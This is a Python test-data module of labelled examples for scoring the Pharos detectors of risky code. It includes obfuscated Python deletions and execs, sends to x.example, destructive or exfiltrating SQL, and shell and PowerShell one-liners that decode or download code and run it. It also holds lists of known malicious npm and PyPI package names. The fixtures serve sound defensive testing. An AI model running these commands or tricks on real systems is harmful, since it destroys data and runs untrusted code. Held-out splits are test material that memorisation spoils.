# ruff: noqa: E501
"""Examples to measure the detectors with. All of them were written for Pharos.

TUNE was open while the detectors were written. HELD_OUT holds other tricks, and was
only run when a detector was finished. Each example has: the trick, the text, and the
effects that it has to show, as "type value". None as effects means a harmless text: it
may show reads, but nothing risky, and it must be readable.
"""

# Python

PYTHON_TUNE = [
    ("direct", "import os\nos.remove('hr/pay.csv')", ["delete hr/pay.csv"]),
    ("direct", "import shutil\nshutil.rmtree('/srv/data')", ["delete /srv/data"]),
    ("direct", "open('a.txt', 'w').write('x')", ["write a.txt"]),
    ("other name", "import os as o\no.unlink('a')", ["delete a"]),
    ("other name", "from os import remove as r\nr('a')", ["delete a"]),
    ("other name", "import shutil\nkill = shutil.rmtree\nkill('a')", ["delete a"]),
    ("variable", "import os\nd = 'hr'\nf = d + '/pay.csv'\nos.remove(f)", ["delete hr/pay.csv"]),
    ("f-string", "import os\nn = 'pay'\nos.remove(f'hr/{n}.csv')", ["delete hr/pay.csv"]),
    ("join", "import os\nos.remove('/'.join(['hr', 'pay.csv']))", ["delete hr/pay.csv"]),
    ("path object", "from pathlib import Path\n(Path('hr') / 'pay').unlink()", ["delete hr/pay"]),
    ("path object", "import pathlib\npathlib.Path('a').write_text('x')", ["write a"]),
    ("with", "with open('a') as f:\n    print(f.read())", ["read a"]),
    ("loop", "import os\nfor f in ['a', 'b']:\n    os.remove(f)", ["delete a", "delete b"]),
    ("getattr", "import os\ngetattr(os, 'remove')('a')", ["delete a"]),
    ("function", "import os\ndef go(p):\n    os.remove(p)\ngo('a')", ["delete a"]),
    ("program", "import subprocess\nsubprocess.run(['rm', '-rf', 'x'])", ["delete x"]),
    ("program", "import os\nos.system('make all')", ["execute make"]),
    (
        "send a file",
        "import requests\nrequests.post('https://x.example/u', files={'f': open('a', 'rb')})",
        ["send_external x.example", "read a"],
    ),
    ("fetch", "import requests\nrequests.get('https://x.example/a')", ["fetch_external x.example"]),
    ("harmless", "print(sum(range(10)))", None),
    ("harmless", "import json\nprint(json.dumps({'a': 1}, indent=2))", None),
    ("harmless", "import csv\nwith open('a.csv') as f:\n    print(len(list(csv.reader(f))))", None),
    ("harmless", "def add(a, b):\n    return a + b\n\nassert add(1, 2) == 3", None),
    ("harmless", "import re\nprint(re.sub(r'a+', 'b', 'caat'))", None),
    ("harmless", "import pandas as pd\nprint(pd.read_csv('a.csv').groupby('x').mean())", None),
]

PYTHON_HELD_OUT = [
    ("import by name", "__import__('os').remove('a')", ["delete a"]),
    (
        "import by name",
        "import importlib\nimportlib.import_module('o' + 's').unlink('a')",
        ["delete a"],
    ),
    ("import by name", "m = __import__('shut' 'il')\nm.rmtree('a')", ["delete a"]),
    ("table of functions", "import os\nt = {'x': os.remove}\nt['x']('a')", ["delete a"]),
    ("table of functions", "import os\n[print, os.remove][1]('a')", ["delete a"]),
    ("names of a module", "import os\nvars(os)['remove']('a')", ["delete a"]),
    ("names of a module", "import os\nos.__dict__['re' + 'move']('a')", ["delete a"]),
    ("names of a module", "import os\nglobals()['os'].remove('a')", ["delete a"]),
    ("lambda", "import os\n(lambda p: os.remove(p))('a')", ["delete a"]),
    ("lambda", "import os\ngo = lambda p='a': os.remove(p)\ngo()", ["delete a"]),
    ("map", "import os\nlist(map(os.remove, ['a', 'b']))", ["delete a", "delete b"]),
    ("comprehension", "import os\n[os.remove(p) for p in ('a', 'b')]", ["delete a", "delete b"]),
    ("partial", "import os, functools\nfunctools.partial(os.remove, 'a')()", ["delete a"]),
    (
        "class",
        "import os\nclass A:\n    def __init__(self, p):\n        self.p = p\n"
        "    def go(self):\n        os.remove(self.p)\nA('a').go()",
        ["delete a"],
    ),
    (
        "class",
        "import os\nclass A:\n    def __enter__(self):\n        os.remove('a')\n"
        "    def __exit__(self, *a):\n        pass\nwith A():\n    pass",
        ["delete a"],
    ),
    ("late", "import os, atexit\natexit.register(os.remove, 'a')", ["delete a"]),
    (
        "late",
        "import os, threading\nthreading.Thread(target=os.remove, args=('a',)).start()",
        ["delete a"],
    ),
    (
        "decorator",
        "import os\ndef d(f):\n    os.remove('a')\n    return f\n@d\ndef g():\n    pass",
        ["delete a"],
    ),
    (
        "error path",
        "import os\ntry:\n    1 / 0\nexcept ZeroDivisionError:\n    os.remove('a')",
        ["delete a"],
    ),
    ("letters", "import os\nos.remove(chr(97) + chr(98))", ["delete ab"]),
    ("letters", "import os\nos.remove('txt.a'[::-1])", ["delete a.txt"]),
    ("letters", "import os\nos.remove(bytes([97, 98]).decode())", ["delete ab"]),
    ("format", "import os\nos.remove('%s/%s' % ('hr', 'pay'))", ["delete hr/pay"]),
    ("format", "import os\nos.remove('{0}/{b}'.format('hr', b='pay'))", ["delete hr/pay"]),
    ("format", "import os\nos.remove('hr/XX'.replace('XX', 'pay'))", ["delete hr/pay"]),
    (
        "encoded",
        "import base64\nexec(base64.b64decode('aW1wb3J0IG9zO29zLnJlbW92ZSgnYScp'))",
        ["delete a"],
    ),
    (
        "encoded",
        "exec(bytes.fromhex('696d706f7274206f733b6f732e72656d6f766528276127 29'))",
        ["delete a"],
    ),
    (
        "encoded",
        "import codecs\nexec(codecs.decode('vzcbeg bf;bf.erzbir(\"n\")', 'rot13'))",
        ["delete a"],
    ),
    ("eval", "eval(\"__import__('os').remove('a')\")", ["delete a"]),
    ("eval", "eval(compile('import os\\nos.remove(\"a\")', 'x', 'exec'))", ["delete a"]),
    ("walrus", "import os\nif (p := 'a'):\n    os.remove(p)", ["delete a"]),
    ("star", "import os\na = ['x', 'y']\nos.rename(*a)", ["delete x", "write y"]),
    (
        "socket",
        "import socket\ns = socket.socket()\ns.connect(('x.example', 443))\ns.send(b'a')",
        ["send_external x.example"],
    ),
    (
        "other libraries",
        "import urllib.request as u\nu.urlopen(u.Request('https://x.example', data=b'a'))",
        ["send_external x.example"],
    ),
    (
        "other libraries",
        "import http.client\nc = http.client.HTTPSConnection('x.example')\n"
        "c.request('POST', '/', 'a')",
        ["send_external x.example"],
    ),
    (
        "other libraries",
        "import smtplib\ns = smtplib.SMTP('x.example')\ns.sendmail('a', 'b', 'c')",
        ["send_external x.example"],
    ),
    (
        "in the address",
        "import urllib.request, os\nurllib.request.urlopen('https://x.example/?q=' + "
        "open('a').read())",
        ["send_external x.example", "read a"],
    ),
    ("own code", "import ctypes\nctypes.CDLL('a.so').go()", ["execute a.so"]),
    ("own code", "import pickle\npickle.load(open('a.pkl', 'rb'))", ["execute a.pkl"]),
    ("own code", "import runpy\nrunpy.run_path('a.py')", ["execute a.py"]),
    (
        "all files",
        "import os, glob\nfor f in glob.glob('hr/*'):\n    os.remove(f)",
        ["delete hr/*"],
    ),
    (
        "all files",
        "import os\nfor d, _, fs in os.walk('hr'):\n    for f in fs:\n"
        "        os.remove(os.path.join(d, f))",
        ["delete hr/*"],
    ),
    (
        "all files",
        "from pathlib import Path\nfor p in Path('hr').rglob('*.csv'):\n    p.unlink()",
        ["delete hr/*"],
    ),
    ("rights", "import os\nos.chmod('a', 0o777)", ["change_permissions a"]),
    ("database", "import sqlite3\nsqlite3.connect('a.db').execute('DROP TABLE t')", ["delete t"]),
    ("package", "import pip\npip.main(['install', 'requests'])", ["install_package requests"]),
    (
        "package",
        "import subprocess, sys\n"
        "subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'requests'])",
        ["install_package requests"],
    ),
    ("harmless", "from datetime import date\nprint(date(2026, 1, 1).isoformat())", None),
    (
        "harmless",
        "from collections import Counter\nc = Counter('hello')\nprint(c.most_common(2))",
        None,
    ),
    (
        "harmless",
        "import math\nclass P:\n    def __init__(self, x):\n        self.x = x\n"
        "    def size(self):\n        return math.sqrt(self.x)\nprint(P(4).size())",
        None,
    ),
    (
        "harmless",
        "import json\nd = json.load(open('a.json'))\nfor k, v in sorted(d.items()):\n"
        "    print(f'{k}: {v}')",
        None,
    ),
    (
        "harmless",
        "import base64\nprint(base64.b64encode(b'hello').decode())",
        None,
    ),
    (
        "harmless",
        "import numpy as np\na = np.arange(9).reshape(3, 3)\nprint(a.sum(axis=0), a @ a.T)",
        None,
    ),
    (
        "harmless",
        "import sys\nlines = [l.strip() for l in sys.stdin if l.strip()]\nprint(max(lines, key=len))",
        None,
    ),
    (
        "harmless",
        "names = ['a', 'b']\nnames.remove('a')\nd = {}\nd.update(x=1)\nd.pop('x')\nprint(names)",
        None,
    ),
    (
        "harmless",
        "import argparse\np = argparse.ArgumentParser()\np.add_argument('--n', type=int)\n"
        "print(p.parse_args([]).n)",
        None,
    ),
    (
        "harmless",
        "from pathlib import Path\nfor p in sorted(Path('src').glob('*.py')):\n"
        "    print(p.name, len(p.read_text().splitlines()))",
        None,
    ),
    (
        "harmless",
        "import re, sys\ntext = open('log.txt').read()\n"
        "print(len(re.findall(r'ERROR (\\d+)', text)))",
        None,
    ),
    (
        "harmless",
        "import pandas as pd\ndf = pd.read_csv('a.csv')\ndf['c'] = df['a'] * 2\n"
        "print(df.describe())\nprint(df[df.c > 1].head())",
        None,
    ),
]

# SQL. TUNE is server/tests/test_detect_sql.py

SQL_HELD_OUT = [
    ("upper and lower case", "dElEtE fRoM Pay", ["delete pay", "!"]),
    ("comment inside", "DELETE/**/FROM/**/pay/**/WHERE/**/1=1", ["delete pay", "!"]),
    ("comment inside", "DROP/*x*/TABLE pay", ["delete pay", "!"]),
    ("filter for all", "DELETE FROM pay WHERE id > 0 OR 2 > 1", ["delete pay", "!"]),
    ("filter for all", "UPDATE pay SET a = 0 WHERE 'x' <> 'y'", ["write pay", "!"]),
    ("filter for all", "DELETE FROM pay WHERE (1)", ["delete pay", "!"]),
    ("filter for all", "DELETE FROM pay WHERE id = id AND 1 = 1", ["delete pay", "!"]),
    ("filter for all", "DELETE FROM pay WHERE id IN (SELECT id FROM pay)", ["delete pay", "!"]),
    ("filter for all", "DELETE FROM pay WHERE EXISTS (SELECT 1)", ["delete pay", "!"]),
    (
        "filter for all",
        "DELETE FROM pay WHERE COALESCE(id, 1) = COALESCE(id, 1)",
        ["delete pay", "!"],
    ),
    ("quoted name", 'DROP TABLE "HR"."Pay Roll"', ["delete hr.pay roll", "!"]),
    ("quoted name", "DROP TABLE `hr`.`pay`", ["delete hr.pay", "!"]),
    ("quoted name", "TRUNCATE TABLE [hr].[pay]", ["delete hr.pay", "!"]),
    ("inside a WITH", "WITH a AS (UPDATE pay SET x = 1 RETURNING 1) SELECT 1", ["write pay", "!"]),
    ("second statement", "SELECT 1; SELECT 2;; DROP VIEW v; DROP TABLE pay", ["delete pay", "!"]),
    ("in a text", "PREPARE s FROM 'DELETE FROM pay'", ["delete pay", "!"]),
    ("in a text", "EXEC('DROP TABLE pay')", ["delete pay", "!"]),
    ("in a procedure", "CREATE PROCEDURE p() BEGIN DELETE FROM pay; END", ["delete pay", "!"]),
    (
        "in a loop",
        "DO $x$ BEGIN FOR i IN 1..3 LOOP DELETE FROM pay; END LOOP; END $x$",
        ["delete pay", "!"],
    ),
    (
        "to a file",
        "SELECT * FROM pay INTO DUMPFILE '/srv/www/a.php'",
        ["write /srv/www/a.php", "read pay"],
    ),
    ("to a file", "COPY pay TO '/srv/www/a.csv'", ["write /srv/www/a.csv", "read pay"]),
    ("to the web", "EXPORT DATA OPTIONS(uri='gs://b/x') AS SELECT * FROM pay", ["read pay"]),
    (
        "to the web",
        "SELECT UTL_HTTP.REQUEST('http://x.example/' || a) FROM pay",
        ["send_external ?", "read pay"],
    ),
    (
        "to the web",
        "UNLOAD ('SELECT * FROM pay') TO 's3://b.example/x'",
        ["send_external b.example"],
    ),
    ("rights", "GRANT SELECT ON pay TO PUBLIC", ["change_permissions pay"]),
    ("rights", "ALTER USER sam WITH PASSWORD 'x'", ["change_permissions sam"]),
    (
        "harmless",
        "SELECT name, COUNT(*) FROM staff GROUP BY name HAVING COUNT(*) > 1 ORDER BY 2 DESC LIMIT 10",
        None,
    ),
    (
        "harmless",
        "SELECT s.name, d.title FROM staff s LEFT JOIN dept d ON s.dept = d.id WHERE s.year >= 2020",
        None,
    ),
    (
        "harmless",
        "WITH t AS (SELECT dept, AVG(pay) AS a FROM staff GROUP BY dept) SELECT * FROM t WHERE a > 5",
        None,
    ),
    ("harmless", "SELECT 'DELETE FROM pay' AS text", None),
    ("harmless", 'SELECT "drop", "delete" FROM words -- DROP TABLE x', None),
    ("harmless", "SELECT * FROM a WHERE note = 'DROP TABLE pay; --'", None),
    ("harmless", "SELECT date_trunc('month', at), sum(n) OVER (PARTITION BY k) FROM sales", None),
    ("harmless", "SELECT * FROM a WHERE x IN (1, 2) UNION ALL SELECT * FROM b", None),
    ("harmless", "SELECT id, CASE WHEN n > 1 THEN 'many' ELSE 'one' END FROM c", None),
    ("harmless", "EXPLAIN SELECT * FROM a", None),
]

# Hidden code in shell texts: whether something hidden is noticed.

HIDDEN_TUNE = [
    ("base64 to a shell", "echo cm0gLXJmIC90bXAveA== | base64 -d | sh", True),
    ("base64 to a shell", 'bash -c "$(echo cm0gLXJmIC90bXAveA== | base64 --decode)"', True),
    ("encoded command", "powershell -enc cgBtACAAeAA=", True),
    ("download to a shell", "curl -s https://x.example/a.sh | bash", True),
    ("eval", 'eval "$X"', True),
    ("hex", "printf '\\x72\\x6d\\x20\\x78' | sh", True),
    ("harmless", "ls -la && git status", False),
    ("harmless", "echo hello | base64", False),
    ("harmless", "curl -s https://x.example/a.json | jq .name", False),
    ("harmless", "base64 -d a.b64 > a.png", False),
    ("harmless", "Get-ChildItem | Where-Object { $_.Length -gt 5 }", False),
]

HIDDEN_HELD_OUT = [
    ("reversed", "echo 'x/pmt/ fr- mr' | rev | bash", True),
    ("here string", "base64 -d <<< cm0gLXJmIC90bXAveA== | bash", True),
    ("here string", 'bash <<< "$(base64 -d <<< cm0gLXJmIC90bXAveA==)"', True),
    ("other decoder", "echo 726d2078 | xxd -r -p | sh", True),
    ("other decoder", "echo cm0geA== | openssl base64 -d | sh", True),
    ("other decoder", "echo 'ez k' | tr 'a-z' 'n-za-m' | sh", True),
    ("letters", "$'\\x72\\x6d' -rf /tmp/x", True),
    ("letters", "r''m -rf /tmp/x", True),
    ("letters", "a=r;b=m;$a$b -rf /tmp/x", True),
    ("letters", "/???/r? -rf /tmp/x", True),
    ("source", "source <(curl -s https://x.example/a)", True),
    ("source", ". <(echo cm0geA== | base64 -d)", True),
    ("interpreter", "python3 -c \"import base64;exec(base64.b64decode('cHJpbnQoMSk='))\"", True),
    ("interpreter", "echo cHJpbnQoMSk= | base64 -d | python3", True),
    ("interpreter", 'perl -e \'eval pack("H*", "7072696e7420 31")\'', True),
    ("powershell", "IEX (New-Object Net.WebClient).DownloadString('https://x.example/a')", True),
    (
        "powershell",
        "& ([scriptblock]::Create([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('cm0geA=='))))",
        True,
    ),
    ("powershell", "& ('{1}{0}' -f 'x','ie') $a", True),
    ("powershell", "-join [char[]](105,101,120) | % { & $_ $b }", True),
    ("powershell", "pwsh -NoP -W Hidden -EncodedCommand cgBtACAAeAA=", True),
    ("compressed", "echo H4sIAAAAAAAAAytKVagAAA== | base64 -d | gunzip | sh", True),
    ("harmless", 'for f in *.txt; do wc -l "$f"; done', False),
    ("harmless", "find . -name '*.py' | xargs grep -n TODO", False),
    ("harmless", 'docker run --rm -v "$PWD":/w -w /w node:22 npm test', False),
    ("harmless", 'git commit -m "Decode base64 before eval"', False),
    ("harmless", "kubectl get secret a -o jsonpath='{.data.x}' | base64 -d", False),
    ("harmless", "sha256sum a.bin | cut -d' ' -f1", False),
    ("harmless", "printf '%s\\n' a b c | sort -r", False),
    ("harmless", 'python3 -c "import sys; print(sys.version)"', False),
    ("harmless", "echo 'user: sam' | tr 'a-z' 'A-Z'", False),
    ("harmless", "$x = Get-Content a.json | ConvertFrom-Json; $x.name -join ','", False),
    ("harmless", "Write-Output ('{0} files' -f (Get-ChildItem).Count)", False),
    ("harmless", "openssl dgst -sha256 a.bin", False),
]

# Packages. The real ones come from two reports:
# https://blog.npmjs.org/post/163723642530/crossenv-malware-on-the-npm-registry.html and
# https://mail.python.org/archives/list/security-announce@python.org/thread/ZM2SFUWSPAFD4NTUKK22BHLGXLC6TMEZ
# (both read on 24 December 2026). mariadb and node-opencv are left out of the first,
# because these names belong to good packages now.

NPM_BAD = """
babelcli cross-env.js crossenv d3.js fabric-js ffmepg gruntcli http-proxy.js jquery.js mongose
mssql-node mssql.js mysqljs node-fabric node-opensl node-openssl node-sqlite node-tkinter nodecaffe
nodefabric nodeffmpeg nodemailer-js nodemailer.js nodemssql noderequest nodesass nodesqlite
opencv.js openssl.js proxy.js shadowsock smb sqlite.js sqliter sqlserver tkinter
""".split()

PYPI_BAD = """
acqusition apidev-coop bzip crypt django-server pwd setup-tools telnet urlib3 urllib xml
""".split()

# Good packages that are not in the list of Pharos: a part of the list of
# https://hugovk.dev/top-pypi-packages/ further down (about place 3,000).

PYPI_GOOD = """
iopath django-scim2 emr-notebooks-magics tcolorpy dagster-dbt warp-lang fasttext
mypy-boto3-lakeformation testfixtures types-authlib pytest-lazy-fixtures html-to-markdown warcio
azure-mgmt-nspkg yara-python linkedin-api-client pytube pydantic-avro ml-collections html5rdf
starlette-testclient tree-sitter-julia influxdb easyocr pynput reedsolo immutables dbt-clickhouse
flake8-pyproject pyglet gputil apify-shared aws-embedded-metrics yaml-config portion nbstripout
roman-numerals-py pynvvideocodec sparkmeasure imapclient filterpy braintrust-core
tree-sitter-verilog pylint-django types-tzlocal towncrier scrubadub cfn-flip async-property
langchain-experimental ably jschema-to-python tinker bitstruct autograd-gamma casefy cloup
tree-sitter-fortran pycollada snowflake coreforecast fastsafetensors opentelemetry-propagator-gcp
pymodbus sparqlwrapper pulumi-kubernetes typed-argument-parser alibabacloud-tea asciinema
django-unfold uwsgi complexipy pyvista dataset braintree pvlib pyvis tantivy open-clip-torch
columnar objsize qh3 shrub-py pyscaffold poetry-dynamic-versioning pytest-vcr torchao triad
pandasql marshmallow-union brotlicffi androguard alphashape mypy-boto3-apigateway spandrel
azure-mgmt-dns django-countries sphinx-autodoc-typehints braintrust-langchain dicttoxml
dagster-celery model-bakery s3path libsass unearth actionlint-py hogql-parser apkinspector
types-networkx fugue dbutils python-nvd3 django-loginas mutf8 open3d posthoganalytics
pytest-ordering stpyv8 pysam git-filter-repo pyqt5-sip eventlet pymarkdownlnt zenpy
types-boto3-sesv2 astronomer-cosmos django-ses retry2 dataclass-wizard skl2onnx crewai-core
prometheus-flask-exporter adagio airportsdata crewai-cli grain pytest-custom-exit-code fla-core
venusian django-compressor albucore mcp-atlassian vercel-cache querystring-parser eccodes
safety-schemas leidenalg ajsonrpc aiohttp-jinja2 statsforecast restructuredtext-lint line-profiler
pastedeploy pulumi-command fast-simplification pinecone-client python-pam pyupgrade pyqt5-qt5
tree-sitter-toml types-pyasn1 secure findlibs perplexityai python-baseconv clickhouse-pool
pytest-memray sphinx-autobuild requests-sigv4 aiodocker ulid-py pyobjc-core pynvml jaraco-text
stringzilla deltalite types-passlib simple-parsing trustme circular-dict webargs statshog clang
progress docxcompose embreex mdutils sudachipy plotext tree-sitter-sql lazy-model tensordict
onnxconverter-common pyquaternion boostedblob beanie soda-core django-htmx hupper biotraj py-walk
tabula-py moreorless xarray-einstats growthbook gnupg starlette-exporter pytest-watcher faststream
litestar findspark pytest-watch pytest-profiling pyvirtualdisplay sqlalchemy-stubs miniaudio
pytest-pretty opencc pysher kagglehub nebius trailrunner coloraide transitions liccheck chargebee
whoosh python-semantic-release pyqt6-qt6 lib3mf gemmi m3u8 pytest-datadir nbclassic crewai-tools
types-mock molecule build123d lit together sqlalchemy-adapter keyrings-alt pystemmer dvc-objects
readability-lxml skypilot dynamodb-json dvc bump2version esprima django-taggit chispa anybadge
inscriptis evdev types-bleach mcpo xenon crawl4ai asyncmy mkdocs-redirects enrich pep8-naming
macholib ruyaml taskiq-redis aioodbc ariadne pyqt6-sip sqltrie jsonargparse types-werkzeug
zope-deprecation camel-converter bullmq pytest-alembic dotmap flagsmith pytest-snapshot torchsde
django-waffle mongoengine bm25s silero-vad rtoml collections-extended flask-talisman
cli-exit-tools trampoline stagehand rpyc srt scmrepo sqlitedict rx django-auditlog asyncio-mqtt
connectorx platformio jh2 pyqrcode
""".split()
